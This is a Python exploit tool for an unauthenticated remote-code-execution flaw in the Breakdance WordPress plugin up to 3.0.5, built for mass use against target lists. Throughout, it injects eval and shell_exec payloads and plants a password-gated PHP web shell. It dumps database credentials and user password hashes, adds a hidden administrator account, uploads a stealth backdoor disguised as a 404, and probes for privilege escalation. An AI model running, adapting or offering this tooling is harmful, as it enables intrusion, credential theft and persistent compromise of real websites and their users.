#!/usr/bin/env python3
"""poc.py - Breakdance <= 3.0.5 unauthenticated RCE (Patchstack PSID fd331fd532cc, no CVE ID assigned yet).

Chain (lab-verified):
  visitor-controlled dynamic-data value -> central pass resolves [breakdance_dynamic field='url_parameters']
  -> element re-parses the resolved value (Google Map ssr / oEmbed ssr / Form field default)
  -> [breakdance_dynamic field=phpreturn code=...] -> eval() -> RCE

The builder flag isRequestFromBuilderSsr() is forgeable in <= 3.0.5:
  POST action=breakdance_server_side_render (no auth, no nonce).

Menu-first operator tool:  python3 poc.py
Script path:               python3 poc.py --url https://host/page --exploit
"""
import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

ROOT = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.join(ROOT, "work")
os.makedirs(WORK, exist_ok=True)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
TIMEOUT = 20
PATCHED_AT = (3, 0, 6)

# payloads (quotes inside the shortcode must be avoided: url_parameters applies
# FILTER_SANITIZE_SPECIAL_CHARS on the GET value -> " becomes &#34;)
SIG = hashlib.md5(b"0").hexdigest()                      # md5(0) = unique marker
PL_PROBE = "[breakdance_dynamic field=phpreturn code=die(md5(0));]"
PL_ABSPATH = "[breakdance_dynamic field=phpreturn code=die(ABSPATH);]"
PL_CMD = "[breakdance_dynamic field=phpreturn code=die(shell_exec(stripslashes($_GET[0])));]"
PL_WRITE = ("[breakdance_dynamic field=phpreturn "
            "code=file_put_contents($_GET[1],base64_decode($_GET[0]));die(md5(0));]")

# param name candidates: url_parameters name is site-configured; second block are
# built-in visitor-controlled dynamic fields (search_query -> s, common_utm_tags)
PARAMS = ["x", "q", "s", "search", "query", "ref", "name", "text", "value", "title",
          "id", "page", "url", "link", "param", "input", "utm_source", "utm_medium",
          "utm_campaign", "utm_term", "utm_content"]

SHELL_SRC = (
    "<?php "
    "if(($_GET['p']??'')!=='{pw}'){{http_response_code(404);exit;}} "
    "$c=base64_decode($_POST['c']??$_GET['c']??''); "
    "if($c){{echo shell_exec($c);}} else {{echo '0xfay:ok';}}"
)

# PHP code channel: the shortcode itself stays quote-free; arbitrary PHP arrives
# in GET param 0 (wp_magic_quotes slashes it -> stripslashes restores it).
PL_EVAL = ("[breakdance_dynamic field=phpreturn "
           "code=eval(stripslashes($_GET[0]));]")

TFM_MASTER = os.path.expanduser("~/BACKDOOR/tfm.php")

SHELL_DIRS = ["wp-content/uploads", "wp-content/uploads/2026", "wp-content/cache",
              "wp-content", "wp-content/plugins", "wp-content/themes", "wp-includes"]


# ---------------------------------------------------------------- http helpers
def add_params(url, extra):
    s = urllib.parse.urlsplit(url)
    q = urllib.parse.parse_qsl(s.query, keep_blank_values=True)
    q += list(extra.items())
    return urllib.parse.urlunsplit((s.scheme, s.netloc, s.path,
                                    urllib.parse.urlencode(q), ""))


def http(url, data=None, timeout=TIMEOUT):
    t0 = time.time()
    if "://" not in url:
        for scheme in ("https://", "http://"):
            st, body, _ = http(scheme + url, data=data, timeout=timeout)
            if st > 0:
                return st, body, time.time() - t0
        return st, body, time.time() - t0
    req = urllib.request.Request(url, data=data, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), time.time() - t0
    except urllib.error.HTTPError as e:
        try:
            body = e.read()
        except Exception:
            body = b""
        return e.code, body, time.time() - t0
    except Exception as e:
        return -1, str(e).encode(), time.time() - t0


def base_url(url):
    s = urllib.parse.urlsplit(url)
    return f"{s.scheme}://{s.netloc}"


# ---------------------------------------------------------------- fingerprint
RE_VER = re.compile(r"bd_ver=(\d+(?:\.\d+)+)")
RE_ANY_VER = re.compile(r"breakdance[^\"'\s]*?[?&]ver=(\d+(?:\.\d+)+)")


def fingerprint(url):
    st, body, _ = http(url)
    txt = body.decode("utf-8", "replace")
    m = RE_VER.search(txt) or RE_ANY_VER.search(txt)
    version = m.group(1) if m else None
    has_bd = bool(m) or "breakdance" in txt.lower()
    vuln = None
    if version:
        try:
            v = tuple(int(x) for x in version.split(".")[:3])
            while len(v) < 3:
                v += (0,)
            vuln = v < PATCHED_AT
        except ValueError:
            vuln = None
    hints = {
        "google_map": "maps.google.com/maps" in txt,
        "oembed": "bde-f-oembed" in txt or "bde-oembed" in txt,
        "form": "bde-form" in txt,
        "dynamic": "breakdance_dynamic" in txt,
    }
    return {"url": url, "status": st, "has_breakdance": has_bd,
            "version": version, "vuln": vuln, "hints": hints}


# ---------------------------------------------------------------- primitives
def _send(url, param, payload, extra=None):
    params = {param: payload}
    if extra:
        params.update(extra)
    u = add_params(url, params)
    # POST only sets the forgeable builder flag; the request stays unauthenticated
    return http(u, data=b"action=breakdance_server_side_render")


def probe(url, param, timeout=TIMEOUT):
    """True if the given param reaches the phpreturn eval sink."""
    st, body, _ = _send(url, param, PL_PROBE)
    return body.strip() == SIG.encode()


def find_param(url, timeout=TIMEOUT):
    for p in PARAMS:
        try:
            if probe(url, p):
                return p
        except Exception:
            continue
    return None


def die_eval(url, param, payload, extra=None, timeout=TIMEOUT):
    st, body, _ = _send(url, param, payload, extra)
    return body.decode("utf-8", "replace")


def cmd(url, param, command, timeout=TIMEOUT):
    return die_eval(url, param, PL_CMD, {"0": command}, timeout=timeout)


def abspath(url, param):
    return die_eval(url, param, PL_ABSPATH).strip()


# ---------------------------------------------------------------- shell deploy
def find_writable_dirs(url, param, abspath_path):
    """Ask the target (via shell) which dirs are writable, preferring webroot dirs."""
    script = ("cd %s 2>/dev/null; for d in %s; do [ -d \"$d\" ] && [ -w \"$d\" ] "
              "&& echo W:$d; done") % (abspath_path.rstrip("/"), " ".join(SHELL_DIRS))
    out = cmd(url, param, script)
    found = [l[2:].strip() for l in out.splitlines() if l.startswith("W:")]
    return found


def write_file(url, param, path, content):
    b64 = base64.b64encode(content.encode()).decode()
    sig = die_eval(url, param, PL_WRITE, {"0": b64, "1": path})
    return sig.strip() == SIG


def shell_call(shell_url, pw, command=None):
    q = {"p": pw}
    if command is not None:
        q["c"] = base64.b64encode(command.encode()).decode()
    st, body, _ = http(add_params(shell_url, q))
    return st, body.decode("utf-8", "replace")


def deploy_shell(url, param, abspath_path):
    """Try webroot-writable dirs first, then /tmp (non-web, reported as such)."""
    pw = "x" + secrets.token_hex(6)
    src = SHELL_SRC.format(pw=pw)
    name = "0xfay_%s.php" % secrets.token_hex(4)
    dirs = find_writable_dirs(url, param, abspath_path)
    rel_paths = list(dirs)
    # mkdir -p uploads when it is missing (writable parent => allow)
    if not dirs:
        cmd(url, param, "cd %s && mkdir -p wp-content/uploads && chmod 777 wp-content/uploads"
            % abspath_path.rstrip("/"))
        dirs = find_writable_dirs(url, param, abspath_path)
        rel_paths = list(dirs)
    for d in rel_paths:
        target = "%s/%s/%s" % (abspath_path.rstrip("/"), d.rstrip("/"), name)
        if not write_file(url, param, target, src):
            continue
        shell_url = "%s/%s" % (base_url(url), "%s/%s" % (d.rstrip("/"), name))
        st, out = shell_call(shell_url, pw, "id")
        if "uid=" in out:
            return {"ok": True, "url": shell_url, "pw": pw, "path": target,
                    "dir": d, "out": out.strip()}
    # last resort: non-web dir
    for d in ("/tmp", "/var/tmp"):
        target = "%s/%s" % (d, name)
        if write_file(url, param, target, src):
            return {"ok": True, "url": None, "pw": pw, "path": target,
                    "dir": d, "out": ""}
    return {"ok": False, "reason": "no writable dir", "pw": pw}


def shell_post(shell_url, pw, command, timeout=TIMEOUT):
    data = urllib.parse.urlencode(
        {"c": base64.b64encode(command.encode()).decode()}).encode()
    st, body, _ = http(add_params(shell_url, {"p": pw}), data=data, timeout=timeout)
    return st, body.decode("utf-8", "replace")


def php_eval(url, param, code, timeout=TIMEOUT):
    """Arbitrary PHP through the phpreturn sink (code must end with die()/exit)."""
    return die_eval(url, param, PL_EVAL, {"0": code}, timeout=timeout)


# ---------------------------------------------------------------- full chain
def chain_recon(url, param, ab):
    r = {"abspath": ab}
    r["id"] = cmd(url, param, "id").strip()
    r["host"] = cmd(url, param, "hostname").strip()
    r["uname"] = cmd(url, param, "uname -sr").strip()
    r["php"] = php_eval(url, param, "die(PHP_VERSION);").strip()
    r["wp"] = php_eval(url, param, "die(get_bloginfo('version'));").strip()
    r["sapi"] = php_eval(url, param, "die(PHP_SAPI.'|'.php_uname('s').'|'.@get_current_user());").strip()
    return r


PHP_HARVEST = (
    "global $wpdb; $p = $wpdb->prefix ?: 'wp_'; "
    "$c = @mysqli_connect(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME); "
    "if (!$c) die('DBERR ' . mysqli_connect_error()); "
    "$cfg = ['DB_NAME'=>DB_NAME,'DB_USER'=>DB_USER,'DB_PASSWORD'=>DB_PASSWORD,"
    "'DB_HOST'=>DB_HOST,'table_prefix'=>$p]; "
    "$q = mysqli_query($c, \"SELECT u.ID,u.user_login,u.user_email,u.user_registered,u.user_pass,"
    "(SELECT m.meta_value FROM {$p}usermeta m WHERE m.user_id=u.ID AND m.meta_key='{$p}capabilities') caps "
    "FROM {$p}users u ORDER BY u.ID\"); "
    "$us = []; while ($x = mysqli_fetch_assoc($q)) { $us[] = $x; } "
    "$pl = get_option('active_plugins'); $th = get_option('template').'/'.get_option('stylesheet'); "
    "die(json_encode(['cfg'=>$cfg,'users'=>$us,'plugins'=>$pl,'theme'=>$th,"
    "'siteurl'=>get_option('siteurl'),'home'=>get_option('home')]));"
)

PHP_CREATE_ADMIN = (
    "global $wpdb; $p = $wpdb->prefix ?: 'wp_'; "
    "$c = @mysqli_connect(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME); "
    "if (!$c) die('DBERR ' . mysqli_connect_error()); "
    "require ABSPATH . 'wp-includes/class-phpass.php'; "
    "$h = new PasswordHash(8, true); $hp = $h->HashPassword('%PW%'); "
    "$l = '%LOGIN%'; $e = '%EMAIL%'; "
    "$esc = function($v) use ($c) { return mysqli_real_escape_string($c, $v); }; "
    "$q = mysqli_query($c, \"SELECT ID FROM {$p}users WHERE user_login='\" . $esc($l) . \"'\"); "
    "if (mysqli_num_rows($q)) { die('EXISTS'); } "
    "mysqli_query($c, \"INSERT INTO {$p}users (user_login,user_pass,user_email,user_registered,user_status,display_name) "
    "VALUES ('\" . $esc($l) . \"','\" . $esc($hp) . \"','\" . $esc($e) . \"',NOW(),0,'\" . $esc($l) . \"')\") or die('E1 ' . mysqli_error($c)); "
    "$id = mysqli_insert_id($c); "
    "$cap = serialize(['administrator' => true]); "
    "mysqli_query($c, \"INSERT INTO {$p}usermeta (user_id,meta_key,meta_value) VALUES ($id,'\" . $p . \"capabilities','\" . $esc($cap) . \"')\") "
    "or die('E2 ' . mysqli_error($c)); "
    "die('UID=' . $id);"
)


def chain_harvest(url, param):
    raw = php_eval(url, param, PHP_HARVEST).strip()
    try:
        d = json.loads(raw)
    except Exception:
        d = {"err": raw[:300]}
    # wp-config readable? (docker-style wp-config stores placeholders; constants are live)
    cfg_src = php_eval(url, param, "die(file_get_contents(ABSPATH.'wp-config.php'));")
    d["wpconfig_len"] = len(cfg_src)
    d["wpconfig_env"] = bool(re.search(r"getenv_docker|getenv\(", cfg_src))
    return d


def verify_wp_admin(base, login, password):
    import http.cookiejar
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    op.addheaders = [("User-Agent", UA)]
    try:
        op.open(base + "/wp-login.php", timeout=TIMEOUT).read(2048)
    except Exception:
        pass
    data = urllib.parse.urlencode({"log": login, "pwd": password,
                                   "wp-submit": "Log In",
                                   "redirect_to": base + "/wp-admin/",
                                   "testcookie": "1"}).encode()
    body, code = b"", -1
    try:
        r = op.open(base + "/wp-login.php", data=data, timeout=TIMEOUT)
        code, body = r.status, r.read(4096)
    except urllib.error.HTTPError as e:
        code, body = e.code, e.read(4096)
    except Exception as e:
        return {"ok": False, "code": -1, "cookies": [], "err": str(e)}
    names = [c.name for c in cj]
    logged = any(n.startswith("wordpress_logged_in") for n in names)
    return {"ok": logged, "code": code, "cookies": names,
            "body_has_dash": b"wp-admin" in body or b"Dashboard" in body}


def chain_admin(url, param, base):
    login = "wp_sup_" + secrets.token_hex(3)
    password = "Zz!" + secrets.token_urlsafe(9) + "9"
    email = login + "@localhost.local"
    code = (PHP_CREATE_ADMIN.replace("%PW%", password)
            .replace("%LOGIN%", login).replace("%EMAIL%", email))
    out = php_eval(url, param, code).strip()
    res = {"login": login, "password": password, "email": email, "raw": out[:200]}
    if out.startswith("UID="):
        res["uid"] = out[4:]
        res["verify"] = verify_wp_admin(base, login, password)
    else:
        res["verify"] = {"ok": False}
    return res


def parse_tfm_meta(data):
    pw = re.search(rb"\$GLOBALS\['K_PW'\]\s*=\s*'([^']+)'", data)
    tok = re.search(rb"\$GLOBALS\['K_T'\]\s*=\s*'([^']+)'", data)
    return (pw.group(1).decode() if pw else None,
            tok.group(1).decode() if tok else None)


def chain_tfm(url, shell):
    """Upload the operator TFM master next to the 0xfay shell and verify it."""
    if not os.path.exists(TFM_MASTER):
        return {"ok": False, "reason": "tfm master not found: " + TFM_MASTER}
    data = open(TFM_MASTER, "rb").read()
    md5l = hashlib.md5(data).hexdigest()
    pw, tok = parse_tfm_meta(data)
    d = shell["path"].rsplit("/", 1)[0]
    name = "wp-options-%s.php" % secrets.token_hex(4)
    target = d + "/" + name
    cmd_txt = "echo %s|base64 -d>%s; md5sum %s" % (
        base64.b64encode(data).decode(), target, target)
    st, out = shell_post(shell["url"], shell["pw"], cmd_txt)
    tfm_url = "%s/%s" % (shell["url"].rsplit("/", 1)[0], name)
    res = {"ok": False, "url": tfm_url, "path": target, "pw": pw, "md5": md5l,
           "md5_match": md5l in out}
    if not res["md5_match"]:
        res["err"] = out.strip()[:200]
        return res
    # stealth: bare GET must look like a plain 404
    st0, body0, _ = http(tfm_url)
    res["stealth_404"] = (st0 == 404)
    # login flow (a=pw + k=pw)
    st1, b1, _ = http(add_params(tfm_url, {"a": "pw"}),
                      data=urllib.parse.urlencode({"k": pw}).encode())
    res["login_ok"] = b'"ok":true' in b1
    # api via header token
    st2, b2, _ = http(add_params(tfm_url, {"a": "ex"}),
                      data=urllib.parse.urlencode(
                          {"c": base64.b64encode(b"id").decode()}).encode(),
                      ) if False else (None, None, None)
    req = urllib.request.Request(
        add_params(tfm_url, {"a": "ex"}),
        data=urllib.parse.urlencode({"c": base64.b64encode(b"id").decode()}).encode(),
        headers={"User-Agent": UA, "X-WP-TS": tok or ""})
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            b2 = r.read()
    except urllib.error.HTTPError as e:
        b2 = e.read()
    except Exception as e:
        b2 = str(e).encode()
    res["ex_ok"] = b"uid=" in b2
    res["ex_out"] = b2.decode("utf-8", "replace")[:200]
    res["ok"] = bool(res["md5_match"] and res["login_ok"] and res["ex_ok"])
    return res


def chain_privesc(url, param):
    checks = {
        "sudo": "command -v sudo >/dev/null 2>&1 && (sudo -n -l 2>&1 | head -5) || echo no-sudo",
        "sudo_id": "command -v sudo >/dev/null 2>&1 && sudo -n id 2>&1 | head -2 || echo no-sudo",
        "suid": "find / -perm -4000 -type f 2>/dev/null | head -25",
        "capabilities": "getcap -r / 2>/dev/null | head -10 || echo no-getcap",
        "passwd_w": "[ -w /etc/passwd ] && echo WRITABLE || echo no",
        "shadow_rd": "[ -r /etc/shadow ] && echo READABLE || echo no",
        "sudoers_w": "[ -w /etc/sudoers ] && echo WRITABLE || echo no",
        "cron_w": "for d in /etc/cron.d /etc/cron.hourly /var/spool/cron/crontabs; do [ -w $d ] && echo W:$d; done; echo done",
        "docker": "[ -S /var/run/docker.sock ] && ([ -w /var/run/docker.sock ] && echo DOCKER_SOCK_WRITABLE || echo docker-sock-ro) || echo no-docker-sock",
        "kernel": "uname -r",
    }
    out = {}
    for k, c in checks.items():
        try:
            out[k] = cmd(url, param, c).strip()[:600]
        except Exception as e:
            out[k] = "ERR " + str(e)
    cand = []
    if "NOPASSWD" in out.get("sudo", "") or out.get("sudo_id", "").startswith("uid=0"):
        cand.append("sudo-nopasswd")
    if "WRITABLE" in out.get("passwd_w", ""):
        cand.append("passwd-writable")
    if "WRITABLE" in out.get("sudoers_w", ""):
        cand.append("sudoers-writable")
    if "W:" in out.get("cron_w", ""):
        cand.append("cron-writable")
    if "DOCKER_SOCK_WRITABLE" in out.get("docker", ""):
        cand.append("docker-sock")
    out["candidates"] = cand
    return out


def do_chain(url, param=None, keep_admin=True):
    print(f"[CHAIN] {url}")
    fp = fingerprint(url)
    if fp["has_breakdance"]:
        tag = {True: "VULN", False: "PATCHED", None: "VER?"}[fp["vuln"]]
        print(f"[SCAN] {url} ver={fp['version'] or '?'} {tag}")
        if fp["vuln"] is False:
            print("[SKIP] patched (>= 3.0.6)")
            return None

    params = [param] if param else PARAMS
    hit = None
    for p in params:
        try:
            if probe(url, p):
                hit = p
                break
        except Exception:
            continue
    if not hit:
        print(f"[NO_RCE] {url} (no param reached the sink: tried {len(params)})")
        return None
    print(f"[PROBE] param={hit} md5(0) marker returned -> phpreturn eval hit")

    ip = cmd(url, hit, "id").strip()
    print(f"[RCE] {ip[:160]}")
    ab = php_eval(url, hit, "die(ABSPATH);").strip() or abspath(url, hit)
    rec = {"url": url, "param": hit, "id": ip, "abspath": ab, "ts": int(time.time())}
    save_append("rce.txt", f"{url} | param={hit} | cmd=id | {ip[:200]}")
    print(f"[ABSPATH] {ab}")

    # 1) lightweight shell in the first web-writable dir
    sh = deploy_shell(url, hit, ab)
    rec["shell"] = sh
    if sh.get("ok") and sh.get("url"):
        print(f"[SHELL] {sh['url']} pw={sh['pw']} dir={sh['dir']}")
        save_append("shells.txt", f"{url} | {sh['url']} | {sh['pw']} | {sh['path']}")
    elif sh.get("ok"):
        print(f"[SHELL_NONWEB] {sh['path']} (not web-reachable)")
    else:
        print(f"[NO_SHELL] {sh.get('reason')}")

    # 2) recon
    rc = chain_recon(url, hit, ab)
    rec["recon"] = rc
    print(f"[RECON] host={rc.get('host')} wp={rc.get('wp')} php={rc.get('php')} "
          f"os={rc.get('uname')} sapi={rc.get('sapi')}")

    # 3) harvest wp-config / DB / users / plugins
    hv = chain_harvest(url, hit)
    rec["harvest"] = hv
    cfg = hv.get("cfg", {})
    if cfg:
        print(f"[WP-CONFIG] DB={cfg.get('DB_NAME')}@{cfg.get('DB_HOST')} "
              f"user={cfg.get('DB_USER')} pass={cfg.get('DB_PASSWORD')} "
              f"prefix={cfg.get('table_prefix')} env_wpconfig={hv.get('wpconfig_env')}")
    users = hv.get("users", [])
    print(f"[USERS] {len(users)} rows; plugins={len(hv.get('plugins') or [])} theme={hv.get('theme')}")
    for u_ in users[:6]:
        print(f"   - id={u_.get('ID')} {u_.get('user_login')} {u_.get('user_email')} "
              f"hash={str(u_.get('user_pass',''))[:20]}... caps={str(u_.get('caps'))[:60]}")

    # 4) WP admin account + login check
    adm = chain_admin(url, hit, base_url(url))
    rec["admin"] = adm
    if adm.get("verify", {}).get("ok"):
        print(f"[ADMIN] {adm['login']} / {adm['password']} (uid={adm.get('uid')}) login OK")
        save_append("admin.txt", f"{url} | {adm['login']} | {adm['password']} | wp-admin verified")
    else:
        print(f"[NO_ADMIN] raw={adm.get('raw')} verify={adm.get('verify')}")

    # 5) persistence: operator TFM master
    tfm = {"ok": False}
    if sh.get("ok") and sh.get("url"):
        tfm = chain_tfm(url, sh)
        rec["tfm"] = tfm
        if tfm.get("ok"):
            print(f"[TFM] {tfm['url']} pw={tfm['pw']} md5={tfm['md5']} "
                  f"login={tfm['login_ok']} ex={tfm['ex_ok']} stealth404={tfm['stealth_404']}")
            save_append("tfm.txt", f"{url} | {tfm['url']} | {tfm['pw']} | {tfm['path']} | md5={tfm['md5']}")
        else:
            print(f"[NO_TFM] {json.dumps({k: tfm.get(k) for k in ('md5_match','login_ok','ex_ok','err')})[:300]}")
    else:
        print("[NO_TFM] needs web-reachable shell")

    # 6) privilege escalation check
    pv = chain_privesc(url, hit)
    rec["privesc"] = pv
    print(f"[PRIVESC] sudo={pv.get('sudo','')[:60]!r} candidates={pv.get('candidates')} "
          f"suid={len(pv.get('suid','').splitlines())} kernel={pv.get('kernel')}")
    if pv.get("candidates"):
        for k in pv["candidates"]:
            print(f"   ! {k}")

    save_append("chain.jsonl", json.dumps(rec))
    with open(os.path.join(WORK, "harvest.jsonl"), "a", encoding="utf-8") as f:
        f.write(json.dumps({"url": url, "recon": rc, "harvest": hv,
                            "admin": {k: adm.get(k) for k in ("login", "password", "uid")},
                            "tfm": {k: tfm.get(k) for k in ("url", "pw", "path", "md5")},
                            "privesc": pv}, ensure_ascii=False) + "\n")
    return rec


# ---------------------------------------------------------------- scan / exploit
def save_append(filename, line):
    with open(os.path.join(WORK, filename), "a", encoding="utf-8") as f:
        f.write(line + "\n")


def do_scan(url):
    fp = fingerprint(url)
    if not fp["has_breakdance"]:
        print(f"[NOBD] {url} status={fp['status']}")
        save_append("scan.jsonl", json.dumps(fp))
        return fp
    tag = {True: "VULN", False: "PATCHED", None: "VER?"}[fp["vuln"]]
    h = ",".join(k for k, v in fp["hints"].items() if v)
    print(f"[{tag}] {url} ver={fp['version'] or '?'} hints[{h or '-'}]")
    save_append("scan.jsonl", json.dumps(fp))
    if fp["vuln"]:
        save_append("vuln.txt", f"{url} | ver={fp['version']} | hints={h or '-'}")
    return fp


def do_exploit(url, param=None, command="id", deploy=False):
    fp = fingerprint(url)
    if fp["has_breakdance"]:
        tag = {True: "VULN", False: "PATCHED", None: "VER?"}[fp["vuln"]]
        print(f"[SCAN] {url} ver={fp['version'] or '?'} {tag}")
        if fp["vuln"] is False:
            print("[SKIP] patched (>= 3.0.6)")
            return None

    params = [param] if param else PARAMS
    hit = None
    for p in params:
        try:
            if probe(url, p):
                hit = p
                break
        except Exception:
            continue
    if not hit:
        print(f"[NO_RCE] {url} (no param reached the sink: tried {len(params)})")
        return None

    print(f"[PROBE] {url} param={hit} md5(0) marker returned -> phpreturn eval hit")
    out = cmd(url, hit, command).strip()
    print(f"[RCE] {url} param={hit} :: {out[:200]}")
    save_append("rce.txt", f"{url} | param={hit} | cmd={command} | {out[:200]}")

    res = {"url": url, "param": hit, "cmd": command, "out": out,
           "abspath": None, "shell": None}
    if not deploy:
        return res

    ab = abspath(url, hit)
    res["abspath"] = ab
    print(f"[ABSPATH] {ab}")
    sh = deploy_shell(url, hit, ab)
    if sh.get("ok"):
        res["shell"] = sh
        if sh.get("url"):
            print(f"[SHELL] {sh['url']} pw={sh['pw']} dir={sh['dir']}")
            save_append("shells.txt", f"{url} | {sh['url']} | {sh['pw']} | {sh['path']}")
        else:
            print(f"[SHELL_NONWEB] {sh['path']} (writable dir {sh['dir']} only, not web-reachable)")
    else:
        print(f"[NO_SHELL] {sh.get('reason')}")
    return res


def read_targets(path):
    out = []
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            out.append(line.split()[0].split("|")[0].strip())
    return out


def mass_scan(path, threads, limit=None):
    tg = read_targets(path)
    if limit:
        tg = tg[:limit]
    print(f"[MASS-SCAN] {len(tg)} targets threads={threads}")
    res = []
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = {ex.submit(do_scan, u): u for u in tg}
        for f in as_completed(futs):
            try:
                res.append(f.result())
            except Exception as e:
                print("[ERR]", futs[f], e)
    vuln = [r for r in res if r.get("vuln")]
    print(f"[MASS-SCAN] done total={len(res)} bd={sum(1 for r in res if r.get('has_breakdance'))} "
          f"vuln={len(vuln)} -> work/scan.jsonl work/vuln.txt")


def mass_exploit(path, threads, limit=None, deploy=False, command="id"):
    tg = read_targets(path)
    if limit:
        tg = tg[:limit]
    print(f"[MASS-EXPLOIT] {len(tg)} targets threads={threads}")
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = {ex.submit(do_exploit, u, None, command, deploy): u for u in tg}
        for f in as_completed(futs):
            try:
                f.result()
            except Exception as e:
                print("[ERR]", futs[f], e)


def mass_chain(path, threads, limit=None):
    tg = read_targets(path)
    if limit:
        tg = tg[:limit]
    print(f"[MASS-CHAIN] {len(tg)} targets threads={threads}")
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = {ex.submit(do_chain, u): u for u in tg}
        for f in as_completed(futs):
            try:
                f.result()
            except Exception as e:
                print("[ERR]", futs[f], e)


# ---------------------------------------------------------------- menu / cli
def menu():
    print("""
Breakdance <= 3.0.5 unauth RCE (PSID fd331fd532cc, CVE ID: unknown)
  1. Single scan     (fingerprint version + sink hints)
  2. Single exploit  (probe param -> RCE -> id -> deploy shell to writable dir)
  3. Full chain      (RCE -> recon -> harvest -> WP admin -> TFM -> privesc)
  4. Mass scan       (targets file -> work/scan.jsonl, work/vuln.txt)
  5. Mass exploit    (targets file -> work/rce.txt, work/shells.txt)
  0. Exit
""")
    choice = input("select> ").strip()
    if choice == "1":
        do_scan(input("url> ").strip())
    elif choice == "2":
        url = input("url> ").strip()
        p = input("param [auto]> ").strip() or None
        c = input("command [id]> ").strip() or "id"
        do_exploit(url, p, c, deploy=True)
    elif choice == "3":
        url = input("url> ").strip()
        p = input("param [auto]> ").strip() or None
        do_chain(url, p)
    elif choice in ("4", "5"):
        path = input("targets file [targets.txt]> ").strip() or "targets.txt"
        th = input("threads [20]> ").strip() or "20"
        if choice == "4":
            mass_scan(path, int(th))
        else:
            mass_exploit(path, int(th), deploy=True)
    return choice


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url")
    ap.add_argument("--file")
    ap.add_argument("--param")
    ap.add_argument("--cmd", default="id")
    ap.add_argument("--exploit", action="store_true")
    ap.add_argument("--deploy", action="store_true")
    ap.add_argument("--chain", action="store_true")
    ap.add_argument("--threads", type=int, default=20)
    ap.add_argument("--limit", type=int)
    a = ap.parse_args()
    if not (a.url or a.file):
        if len(sys.argv) == 1:
            menu()
            return
    if a.url:
        if a.chain:
            do_chain(a.url, a.param)
        elif a.exploit:
            do_exploit(a.url, a.param, a.cmd, deploy=a.deploy)
        else:
            do_scan(a.url)
    elif a.file:
        if a.chain:
            mass_chain(a.file, a.threads, a.limit)
        elif a.exploit:
            mass_exploit(a.file, a.threads, a.limit, deploy=a.deploy, command=a.cmd)
        else:
            mass_scan(a.file, a.threads, a.limit)


if __name__ == "__main__":
    main()
